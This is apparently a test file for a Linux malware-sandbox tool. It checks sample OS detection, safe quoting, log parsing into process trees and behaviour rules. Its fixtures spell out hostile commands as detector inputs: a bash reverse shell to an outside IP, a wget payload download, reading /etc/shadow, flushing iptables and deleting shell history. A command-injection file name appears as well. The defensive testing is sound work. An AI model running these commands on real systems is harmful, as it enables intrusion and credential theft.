import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { chmodSync, mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';

import { BEHAVIOR_RULES, type BehaviorEvent, behaviorsOf } from '../../src/lib/behavior';
import { LINUX_READER } from '../../src/lib/linux-reader';
import { buildSampleTree } from '../../src/lib/sample-tree';
import { autoKind } from '../../src/lib/sandbox-auto';
import { parseDropLine, pickDropped } from '../../src/lib/sandbox-dropped';
import {
  linuxDropStatCommand,
  linuxReadCommand,
  sampleOs,
  shQuote,
} from '../../src/lib/sandbox-linux';

// Sandbox Linux (lib/sandbox-linux.ts).

test('o sistema da amostra', () => {
  const cases: [string, string | null, string | null, 'windows' | 'linux'][] = [
    ['mirai.x86', 'elf', null, 'linux'],
    ['9f86d081', 'elf', null, 'linux'],
    ['install.sh', null, 'shell', 'linux'],
    ['9f86d081', null, 'shell', 'linux'],
    ['fatura.sh', 'pe', null, 'windows'],
    ['fatura.exe', 'pe', null, 'windows'],
    ['a.ps1', null, 'powershell', 'windows'],
    ['x.py', null, 'python', 'windows'],
    ['nota.txt', null, 'shell', 'windows'],
  ];
  for (const [name, type, language, os] of cases) {
    assert.equal(sampleOs(name, type, language), os, `${name} ${type}`);
  }
  assert.equal(autoKind('mirai.arm7', 'elf'), 'programs');
  assert.equal(autoKind('libx.so.1', 'elf'), null);
});

const run = (c: string[]) => execFileSync(c[0], c.slice(1), { encoding: 'utf8' });

test('arquivo gravado: tamanho, hash e pedaços, com nome hostil', () => {
  const dir = mkdtempSync(join(tmpdir(), 'dl-linux-'));
  const path = join(dir, `a'b; $(touch x) "c.sh`);
  writeFileSync(path, 'conteudo do arquivo');
  const stat = parseDropLine(run(linuxDropStatCommand(path, 1000)));
  assert.ok(stat.ok && stat.size === 19, JSON.stringify(stat));
  assert.equal(Buffer.from(run(linuxReadCommand(path, 9, 2)), 'base64').toString(), 'do');
  assert.match(run(linuxDropStatCommand(path, 5)), /^DROP_GRANDE\|19/);
  assert.match(run(linuxDropStatCommand(`${path}x`, 5)), /^DROP_SUMIU/);
  assert.equal(run(['/bin/sh', '-c', `printf %s ${shQuote(path)}`]), path);
});

test('leitor: o daemon tem pai e arquivos, o agente fica de fora, e repetir não perde nada', () => {
  const dir = mkdtempSync(join(tmpdir(), 'dl-leitor-'));
  const event = (id: number, second: number, data: Record<string, string>) =>
    `<Event><System><EventID>${id}</EventID><TimeCreated SystemTime="2026-12-24T01:00:0${second}.500000000Z"/></System><EventData>${Object.entries(
      data,
    )
      .map(([k, v]) => `<Data Name="${k}">${v}</Data>`)
      .join('')}</EventData></Event>`;
  const sysmon = [
    // Datado depois do fork que ele fez, como na VM de verdade.
    event(1, 2, {
      ProcessGuid: '{A}',
      ProcessId: '9000050',
      Image: '/tmp/bot',
      CommandLine: '/tmp/bot x',
      ParentProcessId: '1',
      ParentImage: '/usr/lib/systemd/systemd',
    }),
    event(1, 0, {
      ProcessGuid: '{QGA0}',
      ProcessId: '9000080',
      Image: '/usr/sbin/qemu-ga',
      ParentProcessId: '1',
      ParentImage: '/usr/lib/systemd/systemd',
    }),
    event(1, 3, {
      ProcessGuid: '{QGA2}',
      ProcessId: '9000081',
      Image: '/usr/bin/dash',
      ParentProcessId: '9000080',
      ParentImage: '',
    }),
    event(1, 2, {
      ProcessGuid: '{QGA}',
      ProcessId: '9000070',
      Image: '/usr/bin/dash',
      ParentProcessId: '9000069',
      ParentImage: '/usr/sbin/qemu-ga',
    }),
    event(1, 5, {
      ProcessGuid: '{B}',
      ProcessId: '9000052',
      Image: '/usr/bin/dash',
      ParentProcessId: '9000051',
      ParentImage: '',
    }),
    // A mesma conexao que a auditoria trouxe: uma vez so. E uma que so o Sysmon viu.
    event(3, 6, {
      ProcessGuid: '{?}',
      ProcessId: '9000051',
      DestinationIp: '45.9.9.9',
      DestinationPort: '4444',
    }),
    event(3, 7, {
      ProcessGuid: '{?}',
      ProcessId: '9000051',
      DestinationIp: '1.2.3.4',
      DestinationPort: '80',
    }),
  ];
  const lines = sysmon.map((MESSAGE, i) => JSON.stringify({ __CURSOR: `c${i}`, MESSAGE }));
  writeFileSync(join(dir, 'diario'), `${lines.join('\n')}\n`);
  // Com o cursor, nada de novo.
  const fake = `#!/bin/sh\ncase "$*" in *after-cursor*) ;; *) cat '${dir}/diario' ;; esac\n`;
  writeFileSync(join(dir, 'journalctl'), fake);
  writeFileSync(join(dir, 'systemctl'), '#!/bin/sh\nexit 0\n');
  for (const f of ['journalctl', 'systemctl']) chmodSync(join(dir, f), 0o755);
  const at = (second: number) => (Date.UTC(2026, 11, 24, 1, 0, second) / 1000).toFixed(3);
  const syscall = (second: number, n: number, pid: string, exit: string, key: string) =>
    `type=SYSCALL msg=audit(${at(second)}:${n}): arch=c000003e success=yes exit=${exit} ppid=1 pid=${pid} exe="/tmp/bot" key="${key}"`;
  writeFileSync(
    join(dir, 'audit.log'),
    [
      syscall(2, 1, '9000050', '9000051', 'pr'),
      syscall(3, 2, '9000051', '3', 'fi'),
      `type=CWD msg=audit(${at(3)}:2): cwd="/etc"`,
      `type=PATH msg=audit(${at(3)}:2): item=0 name="cron.d/" nametype=PARENT`,
      `type=PATH msg=audit(${at(3)}:2): item=1 name="cron.d/upd" nametype=CREATE`,
      syscall(4, 3, '9000051', '9000052', 'pr'),
      // O shell do agente, dividido antes de a execucao dele ser datada: tambem fica de fora.
      syscall(1, 5, '9000070', '9000071', 'pr'),
      syscall(4, 6, '9000071', '3', 'fi'),
      `type=CWD msg=audit(${at(4)}:6): cwd="/tmp"`,
      `type=PATH msg=audit(${at(4)}:6): item=1 name="do-agente" nametype=CREATE`,
      ...['0200115C2D0909090000000000000000', '020000007F0000010000000000000000'].flatMap(
        (saddr, i) => [
          syscall(5, 20 + i, '9000051', '-115', 'ne'),
          `type=SOCKADDR msg=audit(${at(5)}:${20 + i}): saddr=${saddr}`,
        ],
      ),
      `type=SYSCALL msg=audit(${at(5)}:30): arch=c000003e success=yes exit=0 ppid=1 pid=9000051 exe="/tmp/bot" key="ne"`,
      `type=SOCKADDR msg=audit(${at(5)}:30): saddr=01002F6465762F6C6F67`,
      // Dividiu-se e nao fez nada: sem evento.
      syscall(4, 4, '9000051', '9000060', 'pr'),
      '',
    ].join('\n'),
  );
  const script = LINUX_READER.replace('/var/lib/.wu', join(dir, 'estado')).replace(
    '/var/log/audit/audit.log',
    join(dir, 'audit.log'),
  );
  const read = (last: number) =>
    JSON.parse(
      execFileSync('python3', ['-c', script, String(last)], {
        encoding: 'utf8',
        env: { ...process.env, PATH: `${dir}:${process.env.PATH}` },
      }),
    ).events as { id: number; rec: number; data: Record<string, string> }[];
  const events = read(0);
  const child = events[1].data;
  assert.equal(child.ParentProcessGuid, '{A}');
  assert.equal(child.CommandLine, '/tmp/bot x');
  assert.deepEqual(
    events.map((e) => [e.id, e.data.ProcessGuid, e.data.TargetFilename ?? '']),
    [
      [1, '{A}', ''],
      [1, child.ProcessGuid, ''],
      [11, child.ProcessGuid, '/etc/cron.d/upd'],
      [3, child.ProcessGuid, ''],
      [1, '{B}', ''],
      [3, child.ProcessGuid, ''],
    ],
  );
  assert.equal(events[3].data.DestinationIp, '45.9.9.9');
  assert.equal(events[3].data.DestinationPort, '4444');
  assert.equal(events[5].data.DestinationIp, '1.2.3.4');
  assert.equal(events[4].data.ParentProcessGuid, child.ProcessGuid);
  // A resposta se perdeu: a mesma leitura de novo; depois, so o que falta.
  assert.deepEqual(read(0), events);
  assert.deepEqual(
    read(3).map((e) => e.rec),
    [4, 5, 6],
  );
});

test('árvore: o que o cron abriu depois do reinício, e nome curto sem confundir', () => {
  const guid = (n: number) => `{${n}}`;
  const p = (n: number, parent: number, Image: string, CommandLine: string, ParentImage = '') => ({
    eventId: 1,
    time: new Date(n * 1000),
    data: {
      ProcessGuid: guid(n),
      ParentProcessGuid: guid(parent),
      ProcessId: String(n),
      Image,
      CommandLine,
      ParentImage,
    },
  });
  const wrote = (n: number, TargetFilename: string) => ({
    eventId: 11,
    time: new Date(n * 1000),
    data: { ProcessGuid: guid(1), TargetFilename },
  });
  const tree = buildSampleTree(
    [
      p(1, 0, '/tmp/bot', '/tmp/bot x'),
      wrote(2, '/var/tmp/.k'),
      wrote(2, '/tmp/resp'),
      p(3, 0, '/usr/bin/dash', '/bin/sh -c /bin/sh /var/tmp/.k', '/usr/sbin/cron'),
      p(4, 0, '/usr/bin/cat', 'cat /tmp/resp'),
      p(5, 0, '/usr/sbin/reboot', 'reboot'),
      p(6, 0, '/usr/bin/bot', 'bot'),
      p(7, 0, '/usr/bin/dash', 'sh -c cat /tmp/resp'),
    ],
    'bot',
  );
  assert.deepEqual(tree.guids(), [guid(1), guid(3)]);
  assert.equal(tree.linked()[0].via, 'dropped');
});

test('o que buscar: persistência primeiro, sem o ruído do sistema', () => {
  const pick = pickDropped(
    [
      '/var/log/syslog',
      '/proc/1/mem',
      '/tmp/dados.log',
      '/etc/cron.d/upd',
      '/dev/shm/.x',
      '/tmp/foto.png',
      '/var/tmp/.k',
    ].map((path) => ({ path, image: null })),
    10,
  ).map((f) => f.path);
  assert.deepEqual(pick, ['/etc/cron.d/upd', '/dev/shm/.x', '/var/tmp/.k', '/tmp/dados.log']);
});

const ev = (eventId: number, data: Record<string, string>): BehaviorEvent => ({
  eventId,
  time: new Date(0),
  image: data.Image ?? null,
  data,
});
const cmd = (CommandLine: string) => ev(1, { CommandLine, Image: '/usr/bin/x' });
const file = (TargetFilename: string) => ev(11, { TargetFilename });

/** Um exemplo de cada regra do Linux. */
const LINUX_POSITIVE: [string, BehaviorEvent[]][] = [
  ['linuxCron', [file('/etc/cron.d/upd')]],
  ['linuxCron', [cmd('crontab -')]],
  ['linuxService', [file('/etc/systemd/system/upd.service')]],
  ['linuxService', [cmd('systemctl enable upd')]],
  ['linuxShellStartup', [file('/root/.bashrc')]],
  ['sshKeys', [file('/root/.ssh/authorized_keys')]],
  ['ldPreload', [file('/etc/ld.so.preload')]],
  ['kernelModule', [cmd('insmod /tmp/r.ko')]],
  ['reverseShell', [cmd('bash -c bash -i >& /dev/tcp/1.2.3.4/4444 0>&1')]],
  ['linuxDownload', [cmd('wget -q http://1.2.3.4/x.sh -O /tmp/x')]],
  ['linuxPasswords', [cmd('cat /etc/shadow')]],
  ['linuxDefenses', [cmd('iptables -F')]],
  ['linuxHistory', [cmd('rm -f /root/.bash_history')]],
  ['linuxImmutable', [cmd('chattr +i /etc/cron.d/upd')]],
  ['linuxKills', [cmd('pkill -f xmrig'), cmd('killall kinsing'), cmd('kill -9 77')]],
  ['linuxHidden', [file('/tmp/.x')]],
  ['linuxRecon', [cmd('uname -a'), cmd('nproc'), cmd('cat /proc/cpuinfo')]],
];

test('comportamentos do Linux, e o uso comum de fora', () => {
  const ids = (...events: BehaviorEvent[]) => behaviorsOf(events).map((b) => b.id);
  for (const [id, events] of LINUX_POSITIVE) assert.ok(ids(...events).includes(id), id);
  const linux = BEHAVIOR_RULES.map((r) => r.id).filter((id) => id.startsWith('linux'));
  assert.ok(linux.every((id) => LINUX_POSITIVE.some(([p]) => p === id)));
  assert.deepEqual(
    ids(
      cmd('ls -la /tmp'),
      cmd('crontab -l'),
      cmd('systemctl status ssh'),
      cmd('kill -9 1'),
      file('/tmp/nota.txt'),
      file('/home/a/.config'),
    ),
    [],
  );
});
